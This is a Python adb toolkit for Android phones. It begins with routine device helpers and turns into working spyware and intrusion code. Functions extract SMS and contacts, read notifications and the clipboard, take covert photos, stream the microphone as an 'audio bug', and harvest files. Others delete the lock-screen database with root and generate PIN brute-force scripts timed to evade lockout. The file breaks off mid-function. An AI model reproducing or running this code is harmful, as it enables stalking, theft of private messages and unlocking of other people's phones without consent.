import subprocess
import re
import time
import os

def run_adb_command(args, capture_output=True):
    """Helper function to run an adb command."""
    command = ["adb"] + args
    try:
        if capture_output:
            result = subprocess.run(command, capture_output=True, text=True, check=False, encoding='utf-8', errors='replace')
            return result.stdout.strip(), result.stderr.strip(), result.returncode
        else:
            # For commands where we want to inherit standard output/input (like shell)
            result = subprocess.run(command)
            return "", "", result.returncode
    except FileNotFoundError:
        return "", "ADB command not found. Ensure adb is in your system PATH.", 1
    except Exception as e:
        return "", str(e), 1

def get_devices():
    """Gets a list of connected adb devices."""
    stdout, stderr, code = run_adb_command(["devices"])
    if code != 0:
        return False, stderr
    
    devices = []
    lines = stdout.split('\n')[1:] # Skip the first line 'List of devices attached'
    for line in lines:
        if line.strip():
            parts = line.split()
            if len(parts) >= 2:
                devices.append({"id": parts[0], "state": parts[1]})
    return True, devices

def get_device_info(device_id=None):
    """Gets basic info about a device."""
    args = ["-s", device_id, "shell", "getprop"] if device_id else ["shell", "getprop"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0:
        return False, "Failed to get device info."
    
    info = {
        "model": "Unknown",
        "brand": "Unknown",
        "android_version": "Unknown"
    }
    
    for line in stdout.split('\n'):
        if "ro.product.model" in line:
            match = re.search(r'\[ro\.product\.model\]: \[(.*?)\]', line)
            if match: info["model"] = match.group(1)
        elif "ro.product.brand" in line:
            match = re.search(r'\[ro\.product\.brand\]: \[(.*?)\]', line)
            if match: info["brand"] = match.group(1)
        elif "ro.build.version.release" in line:
            match = re.search(r'\[ro\.build\.version\.release\]: \[(.*?)\]', line)
            if match: info["android_version"] = match.group(1)
            
    return True, f"{info['brand'].capitalize()} {info['model']} (Android {info['android_version']})"

def reboot_device(device_id=None, mode=None):
    """Reboots the device. mode can be None, 'recovery', or 'bootloader'."""
    args = ["-s", device_id, "reboot"] if device_id else ["reboot"]
    if mode:
        args.append(mode)
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, f"Device rebooting{' into ' + mode if mode else ''}..."
    return False, stderr

def get_battery_level(device_id=None):
    """Gets the device's battery level."""
    args = ["-s", device_id, "shell", "dumpsys", "battery"] if device_id else ["shell", "dumpsys", "battery"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0:
        return False, "Failed to get battery info."
    
    for line in stdout.split('\n'):
        if "level:" in line:
            return True, line.split(':')[1].strip() + "%"
    return False, "Battery level not found."

def get_wlan_ip(device_id=None):
    """Gets the IP address of the device (WLAN/Hotspot/Ethernet)."""
    args = ["-s", device_id, "shell", "ip", "route"] if device_id else ["shell", "ip", "route"]
    stdout, stderr, code = run_adb_command(args)
    
    valid_interfaces = ["wlan", "ap", "rndis", "eth"]
    
    if code == 0:
        for line in stdout.split('\n'):
            for iface in valid_interfaces:
                if iface in line and "src" in line:
                    parts = line.split()
                    if "src" in parts:
                        ip_index = parts.index("src") + 1
                        if ip_index < len(parts):
                            return True, parts[ip_index]
    
    args = ["-s", device_id, "shell", "ip", "addr"] if device_id else ["shell", "ip", "addr"]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        current_iface = None
        for line in stdout.split('\n'):
            if line and line[0].isdigit() and ":" in line:
                current_iface = line.split(':')[1].strip().split('@')[0]
            if "inet " in line and current_iface:
                for iface in valid_interfaces:
                    if current_iface.startswith(iface):
                        ip = line.split()[1].split('/')[0]
                        return True, ip
                
    return False, "IP not found. Is the device connected to WiFi or Hotspot?"

def connect_tcpip(port="5555", device_id=None):
    """Restarts adb daemon to listen on TCP on specified port."""
    args = ["-s", device_id, "tcpip", port] if device_id else ["tcpip", port]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, stdout if stdout else "Restarting in TCP mode..."
    return False, stderr

def connect_wifi(ip_address, port="5555"):
    """Connects to a device over WiFi."""
    stdout, stderr, code = run_adb_command(["connect", f"{ip_address}:{port}"])
    if code == 0:
        return True, stdout
    return False, stderr

def open_shell(device_id=None):
    """Opens an interactive adb shell."""
    args = ["-s", device_id, "shell"] if device_id else ["shell"]
    # We do not capture output here so the user can interact with the shell
    _, _, code = run_adb_command(args, capture_output=False)
    if code == 0:
        return True, "Shell session ended."
    return False, "Shell session failed."

def take_screenshot(output_path="/sdcard/screen.png", local_path="screen.png", device_id=None):
    """Takes a screenshot and pulls it."""
    args_cap = ["-s", device_id, "shell", "screencap", "-p", output_path] if device_id else ["shell", "screencap", "-p", output_path]
    stdout, stderr, code = run_adb_command(args_cap)
    if code != 0:
        return False, "Failed to capture screenshot."
        
    args_pull = ["-s", device_id, "pull", output_path, local_path] if device_id else ["pull", output_path, local_path]
    stdout, stderr, code = run_adb_command(args_pull)
    if code == 0:
        return True, f"Screenshot saved to {local_path}"
    return False, "Failed to pull screenshot."

def install_apk(apk_path, device_id=None):
    """Installs an APK."""
    args = ["-s", device_id, "install", apk_path] if device_id else ["install", apk_path]
    stdout, stderr, code = run_adb_command(args)
    if code == 0 and "Success" in stdout:
        return True, "APK installed successfully."
    return False, stdout or stderr

def uninstall_app(package_name, device_id=None):
    """Uninstalls an application."""
    args = ["-s", device_id, "uninstall", package_name] if device_id else ["uninstall", package_name]
    stdout, stderr, code = run_adb_command(args)
    if code == 0 and "Success" in stdout:
        return True, f"App {package_name} uninstalled successfully."
    return False, stdout or stderr

def list_packages(device_id=None):
    """Lists installed packages (3rd party only by default to keep it clean)."""
    args = ["-s", device_id, "shell", "pm", "list", "packages", "-3"] if device_id else ["shell", "pm", "list", "packages", "-3"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0:
        return False, stderr
    
    packages = []
    for line in stdout.split('\n'):
        if line.startswith("package:"):
            packages.append(line.replace("package:", "").strip())
    return True, packages

def start_scrcpy(device_id=None):
    """Starts screen mirroring using scrcpy if available."""
    command = ["scrcpy"]
    if device_id:
        command.extend(["-s", device_id])
    
    try:
        # Start scrcpy in the background so it doesn't block the TUI
        # We don't use capture_output=True because we want it to open its own window
        subprocess.Popen(command)
        return True, "Scrcpy started. Close the mirroring window to end."
    except FileNotFoundError:
        return False, "scrcpy command not found. Ensure scrcpy is installed and in PATH."
    except Exception as e:
        return False, str(e)

def clear_app_data(package_name, device_id=None):
    """Clears application data."""
    args = ["-s", device_id, "shell", "pm", "clear", package_name] if device_id else ["shell", "pm", "clear", package_name]
    stdout, stderr, code = run_adb_command(args)
    if code == 0 and "Success" in stdout:
        return True, f"Data for {package_name} cleared."
    return False, stdout or stderr

def push_file(local_path, remote_path, device_id=None):
    """Pushes a file to the device."""
    args = ["-s", device_id, "push", local_path, remote_path] if device_id else ["push", local_path, remote_path]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, "File pushed successfully."
    return False, stderr or stdout

def pull_file(remote_path, local_path, device_id=None):
    """Pulls a file from the device."""
    args = ["-s", device_id, "pull", remote_path, local_path] if device_id else ["pull", remote_path, local_path]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, "File pulled successfully."
    return False, stderr or stdout

def get_memory_info(device_id=None):
    """Gets total and free memory."""
    args = ["-s", device_id, "shell", "cat", "/proc/meminfo"] if device_id else ["shell", "cat", "/proc/meminfo"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0:
        return False, "Failed to get memory info."
    
    total = "Unknown"
    free = "Unknown"
    for line in stdout.split('\n'):
        if line.startswith("MemTotal:"):
            total = line.split()[1] + " kB"
        elif line.startswith("MemAvailable:") or line.startswith("MemFree:"):
            free = line.split()[1] + " kB"
            if line.startswith("MemAvailable:"):
                break # MemAvailable is a better metric than MemFree
            
    return True, f"Total RAM: {total} | Available: {free}"

def record_screen(time_limit=10, output_path="/sdcard/screenrecord.mp4", local_path="screenrecord.mp4", device_id=None):
    """Records the screen for a given duration and pulls the file."""
    args_rec = ["-s", device_id, "shell", "screenrecord", "--time-limit", str(time_limit), output_path] if device_id else ["shell", "screenrecord", "--time-limit", str(time_limit), output_path]
    stdout, stderr, code = run_adb_command(args_rec)
    if code != 0:
        return False, "Failed to record screen."
        
    return pull_file(output_path, local_path, device_id)

def get_logcat(lines=50, device_id=None):
    """Gets recent logcat entries."""
    args = ["-s", device_id, "logcat", "-d", "-t", str(lines)] if device_id else ["logcat", "-d", "-t", str(lines)]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, stdout
    return False, stderr

def get_top_processes(lines=15, device_id=None):
    """Gets top CPU/RAM consuming processes."""
    args = ["-s", device_id, "shell", "top", "-n", "1", "-m", str(lines)] if device_id else ["shell", "top", "-n", "1", "-m", str(lines)]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, stdout
    return False, stderr

def inject_input(text, device_id=None):
    """Injects text input into the device."""
    # Escape spaces for shell
    escaped_text = text.replace(" ", "%s")
    args = ["-s", device_id, "shell", "input", "text", escaped_text] if device_id else ["shell", "input", "text", escaped_text]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, f"Input '{text}' injected."
    return False, stderr

def inject_keyevent(keycode, device_id=None):
    """Injects a keyevent (e.g., 26 for Power, 3 for Home)."""
    args = ["-s", device_id, "shell", "input", "keyevent", str(keycode)] if device_id else ["shell", "input", "keyevent", str(keycode)]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, f"Keyevent {keycode} sent."
    return False, stderr

def launch_app(package_name, device_id=None):
    """Launches an app via monkey."""
    args = ["-s", device_id, "shell", "monkey", "-p", package_name, "-c", "android.intent.category.LAUNCHER", "1"] if device_id else ["shell", "monkey", "-p", package_name, "-c", "android.intent.category.LAUNCHER", "1"]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, f"App {package_name} launched."
    return False, stdout or stderr

def execute_payload(script_path, device_id=None):
    """Executes a custom macro script."""
    try:
        with open(script_path, 'r') as f:
            lines = f.readlines()
    except FileNotFoundError:
        return False, f"Payload file {script_path} not found."

    results = []
    for line in lines:
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split()
        cmd = parts[0].upper()
        
        if cmd == "TAP" and len(parts) >= 3:
            s, r, _ = run_adb_command(["-s", device_id, "shell", "input", "tap", parts[1], parts[2]] if device_id else ["shell", "input", "tap", parts[1], parts[2]])
            results.append(f"TAP {parts[1]} {parts[2]}: {'OK' if s=='' else 'FAIL'}")
        elif cmd == "SWIPE" and len(parts) >= 5:
            duration = parts[5] if len(parts) >= 6 else "500"
            s, r, _ = run_adb_command(["-s", device_id, "shell", "input", "swipe", parts[1], parts[2], parts[3], parts[4], duration] if device_id else ["shell", "input", "swipe", parts[1], parts[2], parts[3], parts[4], duration])
            results.append(f"SWIPE: {'OK' if s=='' else 'FAIL'}")
        elif cmd == "TYPE" and len(parts) >= 2:
            text = " ".join(parts[1:]).strip('"\'').replace(" ", "%s")
            s, r, _ = run_adb_command(["-s", device_id, "shell", "input", "text", text] if device_id else ["shell", "input", "text", text])
            results.append(f"TYPE: {'OK' if s=='' else 'FAIL'}")
        elif cmd == "KEY" and len(parts) >= 2:
            s, r, _ = run_adb_command(["-s", device_id, "shell", "input", "keyevent", parts[1]] if device_id else ["shell", "input", "keyevent", parts[1]])
            results.append(f"KEY {parts[1]}: {'OK' if s=='' else 'FAIL'}")
        elif cmd == "WAIT" and len(parts) >= 2:
            time.sleep(float(parts[1]))
            results.append(f"WAIT {parts[1]}s")
        else:
            results.append(f"UNKNOWN CMD: {cmd}")
            
    return True, "\n".join(results)

def extract_apk(package_name, local_path, device_id=None):
    """Finds and pulls an APK from the device."""
    args = ["-s", device_id, "shell", "pm", "path", package_name] if device_id else ["shell", "pm", "path", package_name]
    stdout, stderr, code = run_adb_command(args)
    if code != 0 or not stdout:
        return False, f"Could not find path for {package_name}. Is it installed?"
    
    # stdout is usually "package:/data/app/~~xxxxx==/com.example.app-yyyy==/base.apk"
    path = stdout.replace("package:", "").strip()
    return pull_file(path, local_path, device_id)

def set_battery_level(level, device_id=None):
    """Spoofs battery level."""
    args = ["-s", device_id, "shell", "dumpsys", "battery", "set", "level", str(level)] if device_id else ["shell", "dumpsys", "battery", "set", "level", str(level)]
    stdout, stderr, code = run_adb_command(args)
    return (True, f"Battery spoofed to {level}%") if code == 0 else (False, stderr)

def reset_battery(device_id=None):
    """Resets battery spoofing."""
    args = ["-s", device_id, "shell", "dumpsys", "battery", "reset"] if device_id else ["shell", "dumpsys", "battery", "reset"]
    stdout, stderr, code = run_adb_command(args)
    return (True, "Battery status reset to normal") if code == 0 else (False, stderr)

def grant_permission(package_name, permission, device_id=None):
    """Grants a specific permission to an app."""
    args = ["-s", device_id, "shell", "pm", "grant", package_name, permission] if device_id else ["shell", "pm", "grant", package_name, permission]
    stdout, stderr, code = run_adb_command(args)
    return (True, f"Granted {permission} to {package_name}") if code == 0 else (False, stderr or stdout)

def revoke_permission(package_name, permission, device_id=None):
    """Revokes a specific permission from an app."""
    args = ["-s", device_id, "shell", "pm", "revoke", package_name, permission] if device_id else ["shell", "pm", "revoke", package_name, permission]
    stdout, stderr, code = run_adb_command(args)
    return (True, f"Revoked {permission} from {package_name}") if code == 0 else (False, stderr or stdout)

def forward_port(local_port, remote_port, device_id=None):
    """Forwards PC port to Device port."""
    args = ["-s", device_id, "forward", f"tcp:{local_port}", f"tcp:{remote_port}"] if device_id else ["forward", f"tcp:{local_port}", f"tcp:{remote_port}"]
    stdout, stderr, code = run_adb_command(args)
    return (True, f"Forwarded local port {local_port} to remote {remote_port}") if code == 0 else (False, stderr)

def reverse_port(remote_port, local_port, device_id=None):
    """Reverses Device port to PC port."""
    args = ["-s", device_id, "reverse", f"tcp:{remote_port}", f"tcp:{local_port}"] if device_id else ["reverse", f"tcp:{remote_port}", f"tcp:{local_port}"]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, f"Reversed remote port {remote_port} to local {local_port}"
    return False, stderr

def disable_app(package_name, device_id=None):
    """Disables/hides an application from the user."""
    args = ["-s", device_id, "shell", "pm", "disable-user", "--user", "0", package_name] if device_id else ["shell", "pm", "disable-user", "--user", "0", package_name]
    stdout, stderr, code = run_adb_command(args)
    return (True, f"Successfully disabled {package_name}") if code == 0 else (False, stderr or stdout)

def enable_app(package_name, device_id=None):
    """Re-enables a disabled application."""
    args = ["-s", device_id, "shell", "pm", "enable", package_name] if device_id else ["shell", "pm", "enable", package_name]
    stdout, stderr, code = run_adb_command(args)
    return (True, f"Successfully enabled {package_name}") if code == 0 else (False, stderr or stdout)

def harvest_data(extension, local_dir, device_id=None):
    """Finds all files matching extension and pulls them."""
    if not os.path.exists(local_dir):
        os.makedirs(local_dir)
        
    # Example: adb shell find /sdcard -type f -name "*.jpg"
    args = ["-s", device_id, "shell", "find", "/sdcard", "-type", "f", "-name", f"*{extension}"] if device_id else ["shell", "find", "/sdcard", "-type", "f", "-name", f"*{extension}"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0:
        return False, f"Failed to search for files: {stderr}"
        
    files = [f.strip() for f in stdout.split('\n') if f.strip() and not "Permission denied" in f]
    if not files:
        return True, f"No files found with extension {extension}"
        
    pulled_count = 0
    for file_path in files:
        base_name = os.path.basename(file_path)
        dest_path = os.path.join(local_dir, base_name)
        _, _, code = run_adb_command(["-s", device_id, "pull", file_path, dest_path] if device_id else ["pull", file_path, dest_path])
        if code == 0: pulled_count += 1
            
    return True, f"Harvested {pulled_count}/{len(files)} files into {local_dir}"

def live_interceptor(device_id=None):
    """Starts the getevent interceptor. This runs until interrupted."""
    command = ["adb"]
    if device_id: command.extend(["-s", device_id])
    command.extend(["shell", "getevent"])
    
    try:
        # We spawn it in a new console window to not block the main TUI and look cool
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c", "title COVERT OPS: Live Input Interceptor && echo Press Ctrl+C to stop interception... && " + " ".join(command)], shell=True)
        else:
            # Simple fallback for linux/mac, though Windows is target
            subprocess.Popen(["xterm", "-T", "Live Input Interceptor", "-e", " ".join(command)])
        return True, "Interceptor spawned in new window."
    except Exception as e:
        return False, str(e)

def get_notifications(device_id=None):
    """Parses dumpsys notification to extract active notification text."""
    args = ["-s", device_id, "shell", "dumpsys", "notification", "--noredact"] if device_id else ["shell", "dumpsys", "notification", "--noredact"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0:
        return False, "Failed to fetch notifications."
    
    # Very basic parsing to extract text from the dumpsys output
    notifications = []
    lines = stdout.split('\n')
    for line in lines:
        if "android.title=" in line or "android.text=" in line:
            # Clean up the output slightly
            clean_line = line.strip().replace("android.title=", "Title: ").replace("android.text=", "Text: ")
            notifications.append(clean_line)
            
    if not notifications:
        return True, "No active notifications found."
        
    return True, "\n".join(notifications[:30]) # Limit to 30 lines to avoid spam

def extract_sms(local_path, device_id=None):
    """Extracts SMS database using content provider."""
    args = ["-s", device_id, "shell", "content", "query", "--uri", "content://sms"] if device_id else ["shell", "content", "query", "--uri", "content://sms"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0 or "Permission Denial" in stderr:
        return False, "Failed to extract SMS (Permission denied or not supported on this OS)."
    
    try:
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write(stdout)
        return True, f"SMS database extracted to {local_path} ({len(stdout)} bytes)"
    except Exception as e:
        return False, f"Failed to save SMS file locally: {str(e)}"

def extract_contacts(local_path, device_id=None):
    """Extracts Contacts database using content provider."""
    args = ["-s", device_id, "shell", "content", "query", "--uri", "content://contacts/phones"] if device_id else ["shell", "content", "query", "--uri", "content://contacts/phones"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0 or "Permission Denial" in stderr:
        return False, "Failed to extract Contacts (Permission denied or not supported on this OS)."
    
    try:
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write(stdout)
        return True, f"Contacts database extracted to {local_path} ({len(stdout)} bytes)"
    except Exception as e:
        return False, f"Failed to save Contacts file locally: {str(e)}"

def read_clipboard(device_id=None):
    """Attempts to read the clipboard using service call."""
    # service call clipboard 1/2/3 varies by Android version. 
    # For Android 9/10 standard AOSP it's usually 1 or 2. We'll try 2 first, then 1.
    # Note: Modern Android restricts background clipboard reads heavily.
    args = ["-s", device_id, "shell", "service", "call", "clipboard", "2"] if device_id else ["shell", "service", "call", "clipboard", "2"]
    stdout, stderr, code = run_adb_command(args)
    
    if code == 0 and "Parcel" in stdout:
        # Extremely basic parsing of service call Parcel output
        # Usually text is wrapped in single quotes and spaced out
        try:
            matches = re.findall(r"'([^']*)'", stdout)
            if matches:
                # Filter out pure binary gibberish if possible, keep longest string
                text = max(matches, key=len).replace('.', '')
                return True, f"Clipboard content (Raw Parse): {text}"
        except:
            pass
        return True, f"Raw Clipboard Data:\n{stdout}"
        
    return False, "Failed to read clipboard (Android 10+ restricts this feature)."

def write_clipboard(text, device_id=None):
    """Attempts to write to the clipboard via input keyevent injection or service call."""
    # Injecting directly into the clipboard via service call is very complex without a helper app.
    # We will use an alternative: if a text field is focused, we inject text.
    # Otherwise, we warn the user.
    return False, "Writing to clipboard remotely requires a helper APK on modern Android. Use Inject Text [21] instead if typing is the goal."

def lockdown_device(enable=True, device_id=None):
    """Paralyzes the device by shrinking the display size to 10x10 pixels, or restores it."""
    if enable:
        args1 = ["-s", device_id, "shell", "wm", "size", "10x10"] if device_id else ["shell", "wm", "size", "10x10"]
        args2 = ["-s", device_id, "shell", "wm", "density", "120"] if device_id else ["shell", "wm", "density", "120"]
        s1, r1, c1 = run_adb_command(args1)
        s2, r2, c2 = run_adb_command(args2)
        if c1 == 0 and c2 == 0:
            return True, "Lockdown Protocol ENGAGED. Device display paralyzed."
        return False, f"Lockdown failed: {r1} {r2}"
    else:
        args1 = ["-s", device_id, "shell", "wm", "size", "reset"] if device_id else ["shell", "wm", "size", "reset"]
        args2 = ["-s", device_id, "shell", "wm", "density", "reset"] if device_id else ["shell", "wm", "density", "reset"]
        s1, r1, c1 = run_adb_command(args1)
        s2, r2, c2 = run_adb_command(args2)
        if c1 == 0 and c2 == 0:
            return True, "Lockdown Protocol LIFTED. Device restored to normal."
        return False, f"Restore failed: {r1} {r2}"

def covert_camera(device_id=None):
    """Opens camera, waits, takes a picture, and pulls the newest file."""
    # 1. Launch Camera
    args_launch = ["-s", device_id, "shell", "am", "start", "-a", "android.media.action.IMAGE_CAPTURE"] if device_id else ["shell", "am", "start", "-a", "android.media.action.IMAGE_CAPTURE"]
    run_adb_command(args_launch)
    time.sleep(2.5) # Wait for camera to initialize
    
    # 2. Press Capture Button (Keyevent 27 or 66)
    args_capture = ["-s", device_id, "shell", "input", "keyevent", "27"] if device_id else ["shell", "input", "keyevent", "27"]
    run_adb_command(args_capture)
    time.sleep(2) # Wait for image to save
    
    # 3. Find newest file in DCIM/Camera
    args_find = ["-s", device_id, "shell", "ls", "-t", "/sdcard/DCIM/Camera/"] if device_id else ["shell", "ls", "-t", "/sdcard/DCIM/Camera/"]
    stdout, stderr, code = run_adb_command(args_find)
    if code != 0 or not stdout:
        return False, "Failed to locate camera directory or take picture."
        
    files = stdout.split('\n')
    if files:
        newest_file = files[0].strip()
        remote_path = f"/sdcard/DCIM/Camera/{newest_file}"
        local_dir = "covert_photos"
        if not os.path.exists(local_dir):
            os.makedirs(local_dir)
        local_path = os.path.join(local_dir, newest_file)
        
        # 4. Pull the file
        s, r, c = run_adb_command(["-s", device_id, "pull", remote_path, local_path] if device_id else ["pull", remote_path, local_path])
        
        # Optional: Close camera app
        run_adb_command(["-s", device_id, "shell", "input", "keyevent", "3"] if device_id else ["shell", "input", "keyevent", "3"]) # Home button
        
        if c == 0:
            return True, f"Covert photo captured and saved to {local_path}"
            
    return False, "Failed to retrieve the captured photo."

def full_backup(filename, device_id=None):
    """Executes adb backup to create a full system clone."""
    # Note: Requires user confirmation on the device screen
    args = ["-s", device_id, "backup", "-apk", "-shared", "-all", "-f", filename] if device_id else ["backup", "-apk", "-shared", "-all", "-f", filename]
    
    # Run in subprocess without waiting fully if we want it backgrounded, 
    # but adb backup needs the connection open.
    try:
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c", "title BLACK OPS: The Great Heist && echo Please CONFIRM the backup on the device screen... && " + " ".join(["adb"] + args) + " && pause"], shell=True)
        else:
            subprocess.Popen(["xterm", "-T", "The Great Heist", "-e", " ".join(["adb"] + args)])
        return True, "Backup initiated in new window. IMPORTANT: You must click 'Back up my data' on the target device's screen!"
    except Exception as e:
        return False, str(e)

def stream_camera(facing='front', device_id=None):
    """Uses scrcpy to stream the camera feed directly."""
    command = ["scrcpy", "--video-source=camera", f"--camera-facing={facing}"]
    if device_id:
        command.extend(["-s", device_id])
    
    try:
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c", "title COVERT SURVEILLANCE: Camera Stream && " + " ".join(command)], shell=True)
        else:
            subprocess.Popen(["xterm", "-T", "Camera Stream", "-e", " ".join(command)])
        return True, f"Streaming {facing} camera feed in new window via scrcpy."
    except Exception as e:
        return False, f"Failed to start scrcpy camera stream: {str(e)}"

def stream_audio_bug(device_id=None):
    """Uses scrcpy to stream the microphone audio directly to PC speakers without video."""
    command = ["scrcpy", "--no-video", "--audio-source=mic"]
    if device_id:
        command.extend(["-s", device_id])
    
    try:
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c", "title COVERT SURVEILLANCE: Audio Bug (Live Mic) && echo [LIVE LISTENING MODE ACTIVE] Press Ctrl+C to stop... && " + " ".join(command)], shell=True)
        else:
            subprocess.Popen(["xterm", "-T", "Audio Bug", "-e", " ".join(command)])
        return True, "Audio bug active! Streaming target microphone to your PC speakers."
    except Exception as e:
        return False, f"Failed to start scrcpy audio stream: {str(e)}"

def dismiss_keyguard(device_id=None):
    """Attempts to dismiss a non-secure keyguard (Swipe/Smart Lock)."""
    args = ["-s", device_id, "shell", "wm", "dismiss-keyguard"] if device_id else ["shell", "wm", "dismiss-keyguard"]
    run_adb_command(args)
    # Fallback to menu key injection just in case
    args_fallback = ["-s", device_id, "shell", "input", "keyevent", "82"] if device_id else ["shell", "input", "keyevent", "82"]
    s, r, c = run_adb_command(args_fallback)
    if c == 0:
        return True, "Keyguard dismissal sent. If no PIN was set, the device should be unlocked."
    return False, f"Failed to send dismissal commands: {r}"

def destroy_lock_db(device_id=None):
    """Deletes the Android locksettings database. REQUIRES ROOT."""
    # Attempt to run as su. If device is not rooted, this will return a permission denied error.
    cmd = "rm /data/system/locksettings.db* && rm /data/system/password.key"
    args = ["-s", device_id, "shell", "su", "-c", f"'{cmd}'"] if device_id else ["shell", "su", "-c", f"'{cmd}'"]
    stdout, stderr, code = run_adb_command(args)
    
    if "Permission denied" in stderr or "not found" in stderr:
        return False, "Access Denied: The device must be Rooted and grant 'su' access for the Database Destroyer to work."
    if code == 0:
        return True, "Locksettings database obliterated! Swipe the screen to unlock."
    return False, f"Failed to destroy database: {stderr or stdout}"

def brute_force_pin(pin_length, device_id=None):
    """Generates a python script to brute force the PIN and launches it in a new window."""
    script_name = "brute_forcer.py"
    device_arg = f'"{device_id}"' if device_id else 'None'
    
    script_content = f"""
import subprocess
import time
import sys

def run_adb(args):
    cmd = ["adb"] + args
    subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

device_id = {device_arg}
pin_length = {pin_length}
max_pin = int('9' * pin_length)

print("==================================================")
print("       [ THE PIN BRUTE-FORCER INITIATED ]         ")
print("==================================================")
print(f"Targeting {{pin_length}}-digit PIN (0 to {{max_pin}})")
print("Note: Android locks input for 30s after 5 failed attempts.")
print("This script will automatically pause for 32s every 5 attempts.")
print("Press Ctrl+C at any time to abort the attack.")
print("==================================================\\n")

attempts = 0
for i in range(max_pin + 1):
    pin = str(i).zfill(pin_length)
    print(f"[*] Trying PIN: {{pin}}...", end="\\r")
    sys.stdout.flush()
    
    # Send PIN and press Enter
    args_text = ["-s", device_id, "shell", "input", "text", pin] if device_id else ["shell", "input", "text", pin]
    args_enter = ["-s", device_id, "shell", "input", "keyevent", "66"] if device_id else ["shell", "input", "keyevent", "66"]
    
    run_adb(args_text)
    run_adb(args_enter)
    
    attempts += 1
    if attempts >= 5:
        print(f"\\n[!] 5 attempts reached (Last PIN: {{pin}}). Anti-lockout cooldown triggered. Sleeping 32 seconds...")
        time.sleep(32)
        attempts = 0
    else:
        time.sleep(0.5) # Small delay between fast inputs

print("\\n\\n[+] Brute-force sequence completed.")
input("Press Enter to exit...")
"""
    try:
        with open(script_name, 'w', encoding='utf-8') as f:
            f.write(script_content)
        
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c", "title SECURITY BYPASS: PIN Brute-Forcer && python " + script_name], shell=True)
        else:
            subprocess.Popen(["xterm", "-T", "PIN Brute-Forcer", "-e", "python3 " + script_name])
            
        return True, f"Brute-Forcer spawned in a new window! Attacking {pin_length}-digit PINs..."
    except Exception as e:
        return False, f"Failed to launch brute-forcer: {str(e)}"

def turbo_brute_force_pin(pin_length, device_id=None):
    """Generates an ADAPTIVE brute force script that detects lockout dynamically."""
    script_name = "turbo_brute_forcer.py"
    device_arg = f'"{device_id}"' if device_id else 'None'

    script_content = f"""
import subprocess
import time
import sys

def run_adb(args, capture=False):
    cmd = ["adb"] + args
    if capture:
        result = subprocess.run(cmd, capture_output=True, text=True, encoding='utf-8', errors='replace')
        return result.stdout + result.stderr
    subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return ""

def is_locked(device_id):
    \"\"\"Check if device is still showing lockscreen or in timeout.\"\"\"\
    args = ["-s", device_id, "shell", "dumpsys", "window"] if device_id else ["shell", "dumpsys", "window"]
    out = run_adb(args, capture=True)
    # If lockscreen is showing, these strings appear in window dump
    return "StatusBar" in out or "Keyguard" in out

device_id = {device_arg}
pin_length = {pin_length}
max_pin = int('9' * pin_length)

print("==================================================")
print("     [ TURBO ADAPTIVE BRUTE-FORCER INITIATED ]    ")
print("==================================================")
print(f"Targeting {{pin_length}}-digit PIN (0 to {{max_pin}})")
print("TURBO MODE: Adaptive lockout detection active!")
print("Speed: Up to 2x faster than standard mode.")
print("Press Ctrl+C at any time to abort.")
print("==================================================\\n")

fail_count = 0
total_tried = 0
start_time = time.time()

for i in range(max_pin + 1):
    pin = str(i).zfill(pin_length)
    elapsed = int(time.time() - start_time)
    speed = total_tried / elapsed if elapsed > 0 else 0
    print(f"[*] Trying: {{pin}} | Total: {{total_tried}} | Speed: {{speed:.1f}} PIN/s | Elapsed: {{elapsed}}s   ", end="\\r")
    sys.stdout.flush()

    # Inject the PIN
    args_text = ["-s", device_id, "shell", "input", "text", pin] if device_id else ["shell", "input", "text", pin]
    args_enter = ["-s", device_id, "shell", "input", "keyevent", "66"] if device_id else ["shell", "input", "keyevent", "66"]
    run_adb(args_text)
    run_adb(args_enter)
    time.sleep(0.3) # Faster inter-attempt delay

    fail_count += 1
    total_tried += 1

    if fail_count >= 5:
        # ADAPTIVE: Dynamically check if device is in cooldown
        print(f"\\n[!] 5 attempts reached. Detecting lockout state...")
        time.sleep(2)
        # Try one more dummy input to confirm lockout
        test_out = run_adb(
            ["-s", device_id, "shell", "dumpsys", "window", "|", "grep", "mShowingLockscreen"] if device_id
            else ["shell", "dumpsys", "window"],
            capture=True
        )
        if "mShowingLockscreen=true" in test_out or "StatusBarKeyguard" in test_out:
            print(f"[!] Lockout confirmed. Adaptive sleep: 31 seconds...")
            time.sleep(31)
        else:
            print(f"[~] No lockout detected! Continuing at full speed...")
            time.sleep(1)
        fail_count = 0

print("\\n\\n[+] Brute-force sequence completed!")
input("Press Enter to exit...")
"""
    try:
        with open(script_name, 'w', encoding='utf-8') as f:
            f.write(script_content)
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c", "title TURBO BYPASS: Adaptive PIN Cracker && python " + script_name], shell=True)
        else:
            subprocess.Popen(["xterm", "-T", "Turbo PIN Cracker", "-e", "python3 " + script_name])
